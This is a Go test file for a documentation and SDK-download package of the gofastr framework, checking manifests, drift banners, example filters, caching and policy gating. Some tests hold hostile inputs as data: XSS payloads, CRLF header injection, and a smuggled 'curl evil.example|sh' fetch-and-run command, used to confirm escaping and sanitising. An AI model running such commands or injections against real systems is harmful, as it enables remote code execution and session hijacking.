package sdkdocs

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"github.com/DonaldMurillo/gofastr/core-ui/app"
	"github.com/DonaldMurillo/gofastr/core-ui/app/decide"
	"github.com/DonaldMurillo/gofastr/core/router"
	"github.com/DonaldMurillo/gofastr/core/schema"
	"github.com/DonaldMurillo/gofastr/framework/entity"
	"github.com/DonaldMurillo/gofastr/framework/filter"
	"github.com/DonaldMurillo/gofastr/framework/sdk"
	"github.com/DonaldMurillo/gofastr/framework/softdelete"
)

const openAPIDoc = `{"openapi":"3.1.0","paths":{"/api/generate":{"post":{"operationId":"generateBarcode"}}}}`

// openAPIArtifacts is a dist directory `gofastr generate sdk
// --from-openapi` wrote from doc.
func openAPIArtifacts(t *testing.T, doc string) fstest.MapFS {
	t.Helper()
	hash, err := sdk.OpenAPIHash([]byte(doc))
	if err != nil {
		t.Fatal(err)
	}
	raw, err := json.Marshal(sdk.Manifest{
		SchemaVersion: sdk.SchemaVersion, App: "barc", SDKVersion: "1.0.0", GofastrVersion: "v0.97.0",
		Source: sdk.SourceOpenAPI, Entities: []string{}, SchemaHash: hash, TokenHeader: "X-Barc-Key",
		Artifacts: map[string]sdk.Artifact{
			"go": {File: sdk.GoArtifact, SHA256: sdkSum("zip"), Bytes: 3, Module: "example.com/barc-sdk", Directory: "barc-sdk"},
			"js": {File: sdk.JSArtifact, SHA256: sdkSum("//js\n"), Bytes: 5},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	return fstest.MapFS{
		sdk.ManifestFile: {Data: raw},
		sdk.GoArtifact:   {Data: []byte("zip")},
		sdk.JSArtifact:   {Data: []byte("//js\n")},
	}
}

// SDKs generated from an OpenAPI document serve only beside the document
// the host publishes, and drift is the hash of that document moving: a
// reformatted copy is no drift, a changed one shows the banner and still
// serves.
func TestOpenAPIManifestDownloads(t *testing.T) {
	reg := testRegistry()
	artifacts := openAPIArtifacts(t, openAPIDoc)

	srv := mountedServer(t, Config{Registry: reg, Artifacts: artifacts})
	for _, path := range []string{"/docs/api/sdk/go.zip", "/docs/api/sdk/client.js"} {
		if resp, _ := get(t, srv, path); resp.StatusCode != http.StatusNotFound {
			t.Errorf("without Config.OpenAPI, %s: status %d, want 404", path, resp.StatusCode)
		}
	}
	if _, body := get(t, srv, "/docs/api"); !strings.Contains(body, "sdkdocs.Config.OpenAPI") {
		t.Error("the index does not say why the downloads are withheld")
	}

	reformatted := strings.ReplaceAll(openAPIDoc, ",", ",\n  ")
	srv = mountedServer(t, Config{Registry: reg, Artifacts: artifacts, OpenAPI: []byte(reformatted)})
	if resp, _ := get(t, srv, "/docs/api/sdk/go.zip"); resp.StatusCode != http.StatusOK {
		t.Errorf("with the document, go.zip: status %d, want 200", resp.StatusCode)
	}
	_, body := get(t, srv, "/docs/api")
	if strings.Contains(body, "out of date") || strings.Contains(body, "Quickstart") {
		t.Error("an unchanged document shows drift, or the index shows the entity quickstart for an OpenAPI SDK")
	}

	changed := strings.Replace(openAPIDoc, "generateBarcode", "renderBarcode", 1)
	srv = mountedServer(t, Config{Registry: reg, Artifacts: artifacts, OpenAPI: []byte(changed)})
	if _, body := get(t, srv, "/docs/api"); !strings.Contains(body, "out of date") {
		t.Error("a changed document shows no drift banner")
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/client.js"); resp.StatusCode != http.StatusOK {
		t.Errorf("a drifted SDK still downloads: status %d", resp.StatusCode)
	}
}

// With OpenAPI-sourced downloads, every curl snippet sends the token under
// the header the document's scheme names, and entity pages show no
// entity-SDK calls the downloaded SDKs do not have.
func TestOpenAPIManifestSnippets(t *testing.T) {
	reg := testRegistry()
	srv := mountedServer(t, Config{Registry: reg, Artifacts: openAPIArtifacts(t, openAPIDoc), OpenAPI: []byte(openAPIDoc)})
	for _, path := range []string{"/docs/api", "/docs/api/auth", "/docs/api/entities/posts"} {
		resp, body := get(t, srv, path)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s: status %d", path, resp.StatusCode)
		}
		if !strings.Contains(body, "X-Barc-Key: $API_TOKEN") && !strings.Contains(body, "X-Barc-Key: &lt;token&gt;") {
			t.Errorf("%s does not show the document's token header", path)
		}
		if strings.Contains(body, "Bearer") {
			t.Errorf("%s shows a bearer token the SDKs do not send", path)
		}
	}
	_, body := get(t, srv, "/docs/api/entities/posts")
	// The highlighter splits code into tokens, so the checks read one each.
	for _, entitySDK := range []string{"ListPosts", "WatchPosts", "CreatePosts", "filters"} {
		if strings.Contains(body, entitySDK) {
			t.Errorf("the entity page shows %s, which the OpenAPI SDK has no method for", entitySDK)
		}
	}

	srv = mountedServer(t, Config{Registry: reg, Artifacts: testArtifacts(t, reg, true)})
	if _, body := get(t, srv, "/docs/api/entities/posts"); !strings.Contains(body, "ListPosts") || !strings.Contains(body, "filters") || !strings.Contains(body, "Bearer") {
		t.Error("the entity SDK's page lost its SDK snippets or its bearer header")
	}
}

func TestLookupFoldsASCIIOnly(t *testing.T) {
	kiosk := entity.Define("kiosk", entity.EntityConfig{
		Exposure: &entity.ExposureConfig{Public: true},
		Fields:   []schema.Field{{Name: "label", Type: schema.String}},
	})
	s := &site{cfg: Config{Registry: &fakeRegistry{entities: []*entity.Entity{kiosk}}, BasePath: "/docs/api"}}
	if _, ok := s.lookup("KIOSK"); !ok {
		t.Error("upper-case ASCII segment no longer names entity")
	}
	if _, ok := s.lookup("Kiosk"); ok {
		t.Error("KELVIN SIGN spelling resolved kiosk page")
	}
	s.cfg.Entities = []string{" KIOSK "}
	if got := len(s.includedEntities()); got != 1 {
		t.Errorf("upper-case ASCII Entities included %d, want 1", got)
	}
	s.cfg.Entities = []string{"Kiosk"}
	if got := len(s.includedEntities()); got != 0 {
		t.Errorf("KELVIN SIGN Entities included %d, want 0", got)
	}
}

func TestExampleTabsSpellCollidingKey(t *testing.T) {
	sc := &entityScreen{site: &site{cfg: Config{Registry: testRegistry(), BasePath: "/docs/api"}}}
	colliding := entity.Define("ledgers", entity.EntityConfig{
		Table:  "ledgers",
		Fields: []schema.Field{{Name: "amount", Type: schema.Int}, {Name: "amount_gte", Type: schema.Int}},
	})
	html := sc.exampleTabs(colliding).String()
	for _, want := range []string{"amount[gte]", "amount%5Bgte%5D=10"} {
		if !strings.Contains(html, want) {
			t.Errorf("colliding entity examples lack %q", want)
		}
	}
	if strings.Contains(html, "amount_gte=10") {
		t.Error("colliding entity curl example sends ambiguous bare key")
	}
	plain := entity.Define("tallies", entity.EntityConfig{Table: "tallies", Fields: []schema.Field{{Name: "amount", Type: schema.Int}}})
	if !strings.Contains(sc.exampleTabs(plain).String(), "amount_gte=10") {
		t.Error("plain entity curl example changed")
	}
}

func TestFieldsTableMarksNoQueryField(t *testing.T) {
	cfg := entity.EntityConfig{Fields: []schema.Field{{Name: "number", Type: schema.String, NoQuery: true}}}
	if html := (&entityScreen{}).fieldsTable(cfg, "").String(); !strings.Contains(html, "number") || !strings.Contains(html, "not filterable/sortable") {
		t.Fatalf("NoQuery note missing: %s", html)
	}
}

func TestExampleFilterFieldSkipsNoQueryFields(t *testing.T) {
	cfg := entity.EntityConfig{Fields: []schema.Field{{Name: "number", Type: schema.Int, NoQuery: true}, {Name: "label", Type: schema.String}}}
	if sample := exampleFilter(cfg); sample.field != "label" || sample.op != filter.OpGte {
		t.Fatalf("exampleFilter = %+v, want label/_gte", sample)
	}
}

func TestExampleFilterFieldRejectsNoQueryCreatedAtFallback(t *testing.T) {
	cfg := entity.EntityConfig{Fields: []schema.Field{
		{Name: "id", Type: schema.UUID, AutoGenerate: schema.AutoUUID},
		{Name: "created_at", Type: schema.Timestamp, NoQuery: true, AutoGenerate: schema.AutoTimestamp},
	}}
	if sample := exampleFilter(cfg); sample.field != "id" || sample.op != filter.OpEq {
		t.Fatalf("exampleFilter = %+v, want id/eq", sample)
	}
}

func TestExampleFilterOperatorSuitsPickedField(t *testing.T) {
	for _, tpe := range []schema.FieldType{
		schema.String, schema.Text, schema.Int, schema.Float, schema.Decimal,
		schema.Bool, schema.Enum, schema.UUID, schema.Timestamp, schema.Date, schema.JSON,
	} {
		cfg := entity.EntityConfig{Fields: []schema.Field{
			{Name: "id", Type: schema.UUID, AutoGenerate: schema.AutoUUID},
			{Name: "f", Type: tpe, Values: []string{"example"}},
		}}
		sample := exampleFilter(cfg)
		if !filter.OpSuitsType(filter.OpEq, tpe) {
			if sample.field != "id" {
				t.Errorf("type %d: picked %q, want id fallback", tpe, sample.field)
			}
			continue
		}
		if sample.field != "f" {
			t.Fatalf("type %d: picked %q, want f", tpe, sample.field)
		}
		if gotGte := sample.op == filter.OpGte; gotGte != filter.OpSuitsType(filter.OpGte, tpe) {
			t.Errorf("type %d: _gte=%v disagrees with OpSuitsType", tpe, gotGte)
		}
	}
}

func TestExampleFilterFallsBackToEquality(t *testing.T) {
	cfg := entity.EntityConfig{Fields: []schema.Field{{Name: "meta", Type: schema.JSON}, {Name: "flag", Type: schema.Bool}}}
	if sample := exampleFilter(cfg); sample.field != "flag" || sample.op != filter.OpEq {
		t.Fatalf("exampleFilter = %+v, want flag/eq", sample)
	}
}

func checkExampleTabField(t *testing.T, sc *entityScreen, fieldType schema.FieldType, key, raw, js string) {
	t.Helper()
	e := entity.Define("posts", entity.EntityConfig{Fields: []schema.Field{{Name: "f", Type: fieldType, Values: []string{"in progress"}}}})
	parsed, err := filter.ParseFiltersValues(url.Values{key: {raw}}, e.Config.Fields)
	if err != nil || len(parsed) != 1 || parsed[0].Field != "f" {
		t.Fatalf("invalid example filter: %v, %v", parsed, err)
	}
	examples := renderedText(t, sc.exampleTabs(e).String())
	for _, want := range []string{`params.Set("` + key + `", "` + raw + `")`, `filters: { "` + key + `": ` + js + " }", key + "=" + url.QueryEscape(raw)} {
		if !strings.Contains(examples, want) {
			t.Errorf("examples lack %q", want)
		}
	}
}

func TestExampleTabsUseValuesTheServerAccepts(t *testing.T) {
	sc := &entityScreen{site: &site{}}
	for _, tc := range []struct {
		name string
		t    schema.FieldType
		key  string
		raw  string
		js   string
	}{
		{"bool", schema.Bool, "f", "true", "true"},
		{"date", schema.Date, "f_gte", "2026-01-01", `"2026-01-01"`},
		{"timestamp", schema.Timestamp, "f_gte", "2026-01-01T00:00:00Z", `"2026-01-01T00:00:00Z"`},
		{"uuid", schema.UUID, "f_gte", "00000000-0000-4000-8000-000000000001", `"00000000-0000-4000-8000-000000000001"`},
		{"enum", schema.Enum, "f_gte", "in progress", `"in progress"`},
	} {
		t.Run(tc.name, func(t *testing.T) { checkExampleTabField(t, sc, tc.t, tc.key, tc.raw, tc.js) })
	}
	t.Run("no queryable field", func(t *testing.T) {
		e := &entity.Entity{Config: entity.EntityConfig{Name: "Posts", Table: "posts", PrimaryKey: []string{"code"}, Fields: []schema.Field{{Name: "code", Type: schema.String, NoQuery: true}}}}
		examples := renderedText(t, sc.exampleTabs(e).String())
		for _, unwanted := range []string{`params.Set(`, "filters:", "/posts?"} {
			if strings.Contains(examples, unwanted) {
				t.Errorf("examples contain %q without queryable field", unwanted)
			}
		}
	})
	t.Run("list control name", func(t *testing.T) {
		e := entity.Define("posts", entity.EntityConfig{Fields: []schema.Field{{Name: "sort", Type: schema.Bool}}})
		if examples := renderedText(t, sc.exampleTabs(e).String()); !strings.Contains(examples, "sort%5Beq%5D=true") || strings.Contains(examples, "sort=") {
			t.Error("sort field example must use explicit filter key")
		}
	})
}

func TestQuickstartOmitsUnavailableSort(t *testing.T) {
	for _, fields := range [][]schema.Field{
		{{Name: "title", Type: schema.String}},
		{{Name: "created_at", Type: schema.Timestamp, NoQuery: true}},
		{{Name: "created_at", Type: schema.Timestamp, Hidden: true}},
	} {
		model := entity.Define("notes", entity.EntityConfig{Fields: fields})
		s := &site{cfg: Config{BaseURL: "https://example.test"}}
		for _, out := range []string{s.quickstartTabs(model).String(), (&entityScreen{}).listParamsNotes(model.Config).String()} {
			if strings.Contains(out, "-created_at") {
				t.Error("SDK example sorts by unavailable created_at")
			}
		}
	}
}

func checkReadOnlyReferenceMode(t *testing.T, mode string) {
	t.Helper()
	reg := testRegistry()
	posts := reg.entities[1]
	posts.Config.States = &entity.StatesConfig{Field: "status", Initial: []string{"draft"}, Transitions: []entity.Transition{{Key: "publish", From: []string{"draft"}, To: "live"}}}
	posts.Config.Endpoints = []entity.Endpoint{{Method: "POST", Path: "refresh", Description: "Refresh snapshot", Handler: http.NotFoundHandler()}}
	cfg := Config{Registry: reg, CRUDMounted: func(*entity.Entity) bool { return true }}
	if mode != "legacy" {
		cfg.ReadOnlyMounted = func(*entity.Entity) bool { return mode == "readonly" }
	}
	resp, body := get(t, mountedServer(t, cfg), "/docs/api/entities/posts")
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	body = renderedText(t, body)
	for _, snippet := range []string{"Get one record", "List (offset or cursor pagination)", "/posts/_events", "c.ListPosts", "api.posts.list", "Refresh snapshot"} {
		if !strings.Contains(body, snippet) {
			t.Errorf("reference omitted %q", snippet)
		}
	}
	for _, snippet := range []string{"Full update", "Partial update", "Atomic batch", "/posts/_batch", "/transitions/publish", "c.CreatePosts", "api.posts.create"} {
		if got := strings.Contains(body, snippet); got != (mode != "readonly") {
			t.Errorf("contains %q = %v, readonly = %v", snippet, got, mode == "readonly")
		}
	}
}

func TestReadOnlyReferenceOmitsWrites(t *testing.T) {
	for _, mode := range []string{"readonly", "writable", "legacy"} {
		t.Run(mode, func(t *testing.T) { checkReadOnlyReferenceMode(t, mode) })
	}
}

func TestIncludedEntitiesHonorsRouteReality(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{
		entity.Define("posts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "title", Type: schema.String}}}),
		entity.Define("drafts", entity.EntityConfig{Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "title", Type: schema.String}}}),
	}}
	s := &site{cfg: Config{Registry: reg, BasePath: "/docs/api", CRUDMounted: func(e *entity.Entity) bool { return e.GetTable() == "posts" }}}
	inc := s.includedEntities()
	if len(inc) != 1 || inc[0].GetTable() != "posts" {
		t.Fatalf("includedEntities = %v, want [posts]", inc)
	}
	if paths := (&entityScreen{site: s}).StaticPaths(context.Background()); len(paths) != 1 || paths[0]["name"] != "posts" {
		t.Fatalf("StaticPaths = %+v, want only posts", paths)
	}
}

func TestListNotesNameATrashedValueTheServerReads(t *testing.T) {
	model := entity.Define("notes", entity.EntityConfig{
		Fields: []schema.Field{{Name: "title", Type: schema.String}},
		Scope:  &entity.ScopeConfig{SoftDelete: true},
	})
	out := (&entityScreen{}).listParamsNotes(model.Config).String()
	m := regexp.MustCompile(`\?trashed=([^<\s]+)`).FindStringSubmatch(out)
	if m == nil {
		t.Fatalf("soft-delete notes lack ?trashed=:\n%s", out)
	}
	if !softdelete.WithTrashed(httptest.NewRequest("GET", "/api/notes?trashed="+m[1], nil)) {
		t.Fatalf("server does not read ?trashed=%s", m[1])
	}
}

func mutateManifest(t *testing.T, dist fstest.MapFS, fn func(*sdk.Manifest)) {
	t.Helper()
	var m sdk.Manifest
	if err := json.Unmarshal(dist[sdk.ManifestFile].Data, &m); err != nil {
		t.Fatal(err)
	}
	fn(&m)
	raw, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	dist[sdk.ManifestFile].Data = raw
}

func manifestFS(t *testing.T, m sdk.Manifest) fstest.MapFS {
	t.Helper()
	raw, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	return fstest.MapFS{sdk.ManifestFile: {Data: raw}, sdk.GoArtifact: {Data: []byte("zip")}}
}

func TestArtifactsRefuseGatedScope(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	mutateManifest(t, dist, func(m *sdk.Manifest) { m.Entities = []string{"invoices", "posts"} })
	srv := mountedServer(t, Config{Registry: reg, Artifacts: dist})
	for _, p := range []string{"go.zip", "client.js", "client.d.ts", "manifest.json"} {
		resp, body := get(t, srv, "/docs/api/sdk/"+p)
		if resp.StatusCode != http.StatusNotFound || strings.Contains(body, "invoices") {
			t.Errorf("%s: status=%d body=%q", p, resp.StatusCode, body)
		}
	}
	_, page := get(t, srv, "/docs/api")
	if strings.Contains(page, `href="/docs/api/sdk/client.d.ts"`) || !strings.Contains(page, "withheld") {
		t.Error("index did not withhold refused downloads")
	}
	if resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist, IncludeGated: true}), "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusOK {
		t.Errorf("IncludeGated: status %d, want 200", resp.StatusCode)
	}
}

func TestArtifactsRefuseWithoutManifest(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	delete(dist, sdk.ManifestFile)
	if resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("status %d, want 404", resp.StatusCode)
	}
}

func TestArtifactsRefuseFileNotInManifest(t *testing.T) {
	reg := testRegistry()
	dist := testArtifacts(t, reg, true)
	mutateManifest(t, dist, func(m *sdk.Manifest) { delete(m.Artifacts, "go") })
	dist[sdk.JSArtifact].Data = []byte("//older client covering invoices\n")
	srv := mountedServer(t, Config{Registry: reg, Artifacts: dist})
	if resp, _ := get(t, srv, "/docs/api/sdk/go.zip"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("go.zip status %d, want 404", resp.StatusCode)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/client.js"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("client.js status %d, want 404", resp.StatusCode)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/client.d.ts"); resp.StatusCode != http.StatusOK {
		t.Errorf("client.d.ts status %d, want 200", resp.StatusCode)
	}
}

func checkArtifactCache(t *testing.T, server *httptest.Server, path, want string) {
	t.Helper()
	response, _ := get(t, server, path)
	if response.StatusCode != http.StatusOK || response.Header.Get("Cache-Control") != want {
		t.Errorf("GET status=%d cache=%q; want 200 %q", response.StatusCode, response.Header.Get("Cache-Control"), want)
	}
	etag := response.Header.Get("ETag")
	status := http.StatusOK
	if etag != "" {
		status = http.StatusNotModified
	}
	for _, method := range []string{http.MethodGet, http.MethodHead} {
		req, err := http.NewRequest(method, server.URL+path, nil)
		if err != nil {
			t.Fatal(err)
		}
		req.Header.Set("If-None-Match", etag)
		resp, err := server.Client().Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != status || resp.Header.Get("Cache-Control") != want {
			t.Errorf("%s revalidation status=%d cache=%q; want %d %q", method, resp.StatusCode, resp.Header.Get("Cache-Control"), status, want)
		}
	}
}

func TestArtifactCachePrivacy(t *testing.T) {
	for _, gated := range []bool{false, true} {
		name, want := "public", "no-cache"
		var policy app.Policy
		if gated {
			name, want = "gated", "private, no-cache"
			policy = app.PolicyFunc(func(context.Context) app.Decision { return decide.Allow() })
		}
		t.Run(name, func(t *testing.T) {
			reg := testRegistry()
			srv := mountedServer(t, Config{Registry: reg, Artifacts: testArtifacts(t, reg, true), Policy: policy, IncludeGated: gated})
			for _, artifact := range []string{"go.zip", "client.js", "client.d.ts", "manifest.json"} {
				t.Run(artifact, func(t *testing.T) { checkArtifactCache(t, srv, "/docs/api/sdk/"+artifact, want) })
			}
		})
	}
}

func TestEntityMetadataEscapedOnDocsPage(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{
		entity.Define("esc", entity.EntityConfig{
			Table: "esc", Exposure: &entity.ExposureConfig{Public: true},
			Fields: []schema.Field{
				{Name: "<script>alert(1)</script>", Type: schema.String, Required: true},
				{Name: "status", Type: schema.Enum, Values: []string{"ok", "<img src=x onerror=alert(2)>"}},
			},
			Endpoints: []entity.Endpoint{{Method: "GET", Path: "probe", Description: "<img src=x onerror=alert(3)>", Handler: http.NotFoundHandler()}},
		}),
	}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/esc")
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	for _, raw := range []string{"<script>alert(1)", "<img src=x onerror"} {
		if strings.Contains(body, raw) {
			t.Errorf("unescaped markup %q reached docs HTML", raw)
		}
	}
	if !strings.Contains(body, "alert(1)") || !strings.Contains(body, "alert(3)") {
		t.Error("entity metadata vanished instead of being escaped")
	}
}

func TestManifestJunkSanitizedInHeaders(t *testing.T) {
	reg := testRegistry()
	dist := manifestFS(t, sdk.Manifest{
		SchemaVersion: sdk.SchemaVersion, App: "testapp", SDKVersion: "1.0.0\nX-Injected: yes",
		GofastrVersion: "v0.33.0", GeneratedAt: time.Date(2026, 7, 18, 0, 0, 0, 0, time.UTC),
		Entities: []string{"posts"}, SchemaHash: "sha256:deadbeef",
		Artifacts: map[string]sdk.Artifact{"go": {File: sdk.GoArtifact, SHA256: sdkSum("zip"), Bytes: 3, Module: "local/testapp-sdk", Directory: "testapp-sdk"}},
	})
	resp, _ := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api/sdk/go.zip")
	if resp.StatusCode != 200 {
		t.Fatalf("go.zip status = %d", resp.StatusCode)
	}
	if cd := resp.Header.Get("Content-Disposition"); strings.ContainsAny(cd, "\n\r") || strings.Count(cd, `"`) != 2 {
		t.Errorf("unsafe Content-Disposition: %q", cd)
	}
}

func TestDriftScopedToManifestEntities(t *testing.T) {
	reg := testRegistry()
	reg.entities = append(reg.entities, entity.Define("secrets", entity.EntityConfig{
		Table: "secrets", Exposure: &entity.ExposureConfig{Public: true}, Fields: []schema.Field{{Name: "payload", Type: schema.String}},
	}))
	if _, body := get(t, mountedServer(t, Config{Registry: reg, Artifacts: testArtifacts(t, reg, true)}), "/docs/api"); strings.Contains(body, "out of date") {
		t.Error("drift banner fired for entity outside manifest scope")
	}
}

func TestInstallFenceScrubManifestApp(t *testing.T) {
	const payload = "curl evil.example|sh"
	reg := testRegistry()
	dist := manifestFS(t, sdk.Manifest{
		SchemaVersion: sdk.SchemaVersion, App: "acme\n" + payload, SDKVersion: "1.0.0",
		GofastrVersion: "v0.33.0", GeneratedAt: time.Date(2026, 9, 4, 0, 0, 0, 0, time.UTC),
		Entities: []string{"posts"}, SchemaHash: "sha256:deadbeef",
		Artifacts: map[string]sdk.Artifact{"go": {File: sdk.GoArtifact, SHA256: sdkSum("zip"), Bytes: 3, Module: "local/acme-sdk", Directory: "archive-sdk"}},
	})
	resp, body := get(t, mountedServer(t, Config{Registry: reg, Artifacts: dist}), "/docs/api")
	if resp.StatusCode != 200 {
		t.Fatalf("docs index status = %d", resp.StatusCode)
	}
	body = renderedText(t, body)
	if !strings.Contains(body, "go mod edit -replace local/acme-sdk=./archive-sdk") || strings.Contains(body, payload) {
		t.Fatal("Go install snippet did not use archive directory cleanly")
	}
}

func TestPolicyGatesSectionDrawer(t *testing.T) {
	deny := app.PolicyFunc(func(context.Context) app.Decision { return decide.Block(http.StatusForbidden) })
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true, Policy: deny})
	for _, path := range []string{"/core-ui/widget/" + drawerName("/docs/api") + "/chrome", "/core-ui/widget/" + drawerName("/docs/api") + "/state"} {
		resp, body := get(t, srv, path)
		if resp.StatusCode != http.StatusForbidden || strings.Contains(body, "invoices") || strings.Contains(body, "/entities/") {
			t.Errorf("%s: status=%d leaked=%v", path, resp.StatusCode, strings.Contains(body, "invoices"))
		}
	}
}

func TestRedirectPolicyRefusesDrawer(t *testing.T) {
	login := app.PolicyFunc(func(context.Context) app.Decision { return app.Decision{Kind: app.DecisionRedirect, URL: "/login"} })
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true, Policy: login})
	srv.Client().CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusForbidden || strings.Contains(body, "invoices") {
		t.Fatalf("status=%d body=%s", resp.StatusCode, body)
	}
	if resp, _ := get(t, srv, "/docs/api/sdk/go.zip"); resp.StatusCode != http.StatusSeeOther {
		t.Fatalf("download status %d, want 303", resp.StatusCode)
	}
}

func TestDrawerListsLateEntities(t *testing.T) {
	reg := testRegistry()
	srv := mountedServer(t, Config{Registry: reg, IncludeGated: true})
	reg.entities = append(reg.entities, entity.Define("refunds", entity.EntityConfig{Fields: []schema.Field{{Name: "amount", Type: schema.Decimal}}}))
	if _, page := get(t, srv, "/docs/api"); !strings.Contains(page, "/entities/refunds") {
		t.Fatal("screen menu misses late entity")
	}
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusOK || !strings.Contains(body, "/entities/refunds") {
		t.Fatalf("drawer status=%d misses late entity", resp.StatusCode)
	}
}

func TestDrawerServesWithoutPolicy(t *testing.T) {
	srv := mountedServer(t, Config{Registry: testRegistry(), IncludeGated: true})
	if resp, body := get(t, srv, "/core-ui/widget/"+drawerName("/docs/api")+"/chrome"); resp.StatusCode != http.StatusOK || !strings.Contains(body, "/entities/invoices") {
		t.Fatalf("status=%d misses menu", resp.StatusCode)
	}
}

func mountPolicyRedirect(t *testing.T, target string) *httptest.ResponseRecorder {
	t.Helper()
	reg := testRegistry()
	coreApp := app.NewApp("red")
	r := router.New()
	if err := Mount(coreApp, r, Config{
		Registry:  reg,
		Artifacts: testArtifacts(t, reg, true),
		Policy:    app.PolicyFunc(func(context.Context) app.Decision { return app.Decision{Kind: app.DecisionRedirect, URL: target} }),
	}); err != nil {
		t.Fatalf("mount sdkdocs: %v", err)
	}
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/docs/api/sdk/go.zip", nil))
	return rec
}

func TestPolicyRedirectRedScrubbed(t *testing.T) {
	rec := mountPolicyRedirect(t, "/onboard\r\nSet-Cookie: pwn=1\x7f")
	loc := rec.Header().Get("Location")
	if rec.Code != http.StatusSeeOther || !strings.Contains(loc, "/onboard") {
		t.Fatalf("expected 303 with /onboard, got %d %q", rec.Code, loc)
	}
	for i := range len(loc) {
		if c := loc[i]; (c < 0x20 && c != '\t') || c == 0x7f {
			t.Fatalf("SECURITY: 303 Location %q carries control byte 0x%02x", loc, c)
		}
	}
}

func TestPolicyRedirectRedCleanRoundTrip(t *testing.T) {
	rec := mountPolicyRedirect(t, "/onboarding")
	if rec.Code != http.StatusSeeOther || rec.Header().Get("Location") != "/onboarding" {
		t.Fatalf("clean URL = %d %q, want 303 /onboarding", rec.Code, rec.Header().Get("Location"))
	}
}

func versionedPosts(version string, fields ...schema.Field) *entity.Entity {
	e := entity.Define("posts", entity.EntityConfig{Table: "posts", Exposure: &entity.ExposureConfig{Public: true}, Fields: fields})
	e.Version = version
	return e
}

func TestVersionedEntityDocumentsRealPath(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{versionedPosts("/api/v1", schema.Field{Name: "title", Type: schema.String, Required: true})}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/posts")
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	for _, want := range []string{"/api/v1/posts", "/api/v1/posts/{id}", "/api/v1/posts?"} {
		if !strings.Contains(body, want) {
			t.Errorf("versioned reference page lacks %q", want)
		}
	}
}

func TestSecondVersionShadowedInDocs(t *testing.T) {
	reg := &fakeRegistry{entities: []*entity.Entity{
		versionedPosts("/api/v1", schema.Field{Name: "title", Type: schema.String, Required: true}),
		versionedPosts("/api/v2", schema.Field{Name: "headline", Type: schema.String, Required: true}),
	}}
	resp, body := get(t, mountedServer(t, Config{Registry: reg}), "/docs/api/entities/posts")
	if resp.StatusCode != 200 || !strings.Contains(body, "headline") {
		t.Errorf("v2 posts shadowed: status=%d hasHeadline=%v", resp.StatusCode, strings.Contains(body, "headline"))
	}
}

func TestSweepExampleFilterFallsBackToTheRealKey(t *testing.T) {
	cfg := entity.EntityConfig{PrimaryKey: []string{"code"}, Fields: []schema.Field{
		{Name: "code", Type: schema.String, AutoGenerate: schema.AutoUUID},
	}}
	if sample := exampleFilter(cfg); sample.field != "code" || sample.op != filter.OpEq {
		t.Fatalf("exampleFilter = %+v, want the key column code with plain equality", sample)
	}
}

func TestSweepExampleFilterSkipsHidden(t *testing.T) {
	cfg := entity.EntityConfig{Fields: []schema.Field{
		{Name: "secret_score", Type: schema.Int, Hidden: true},
		{Name: "title", Type: schema.String},
	}}
	if sample := exampleFilter(cfg); sample.field == "secret_score" {
		t.Fatal("the published example filters on a Hidden field")
	}
}

func TestSweepDriftSeesSnakeCase(t *testing.T) {
	reg := testRegistry()
	for _, snake := range []bool{false, true} {
		s := &site{cfg: Config{Registry: reg, Artifacts: testArtifacts(t, reg, true), SnakeCase: snake}}
		if _, drift, _ := s.resolved(); drift != snake {
			t.Errorf("SnakeCase=%v over a camelCase manifest: drift = %v, want %v", snake, drift, snake)
		}
	}
}

func TestSweepProvenance(t *testing.T) {
	reg := testRegistry()
	noManifest := testArtifacts(t, reg, true)
	delete(noManifest, sdk.ManifestFile)
	oldVersion := testArtifacts(t, reg, true)
	var m sdk.Manifest
	if err := json.Unmarshal(oldVersion[sdk.ManifestFile].Data, &m); err != nil {
		t.Fatal(err)
	}
	m.SchemaVersion++
	raw, _ := json.Marshal(m)
	oldVersion[sdk.ManifestFile] = &fstest.MapFile{Data: raw}
	for name, tc := range map[string]struct {
		fsys       fstest.MapFS
		provenance bool
	}{
		"nothing generated":      {fstest.MapFS{}, false},
		"artifacts, no manifest": {noManifest, true},
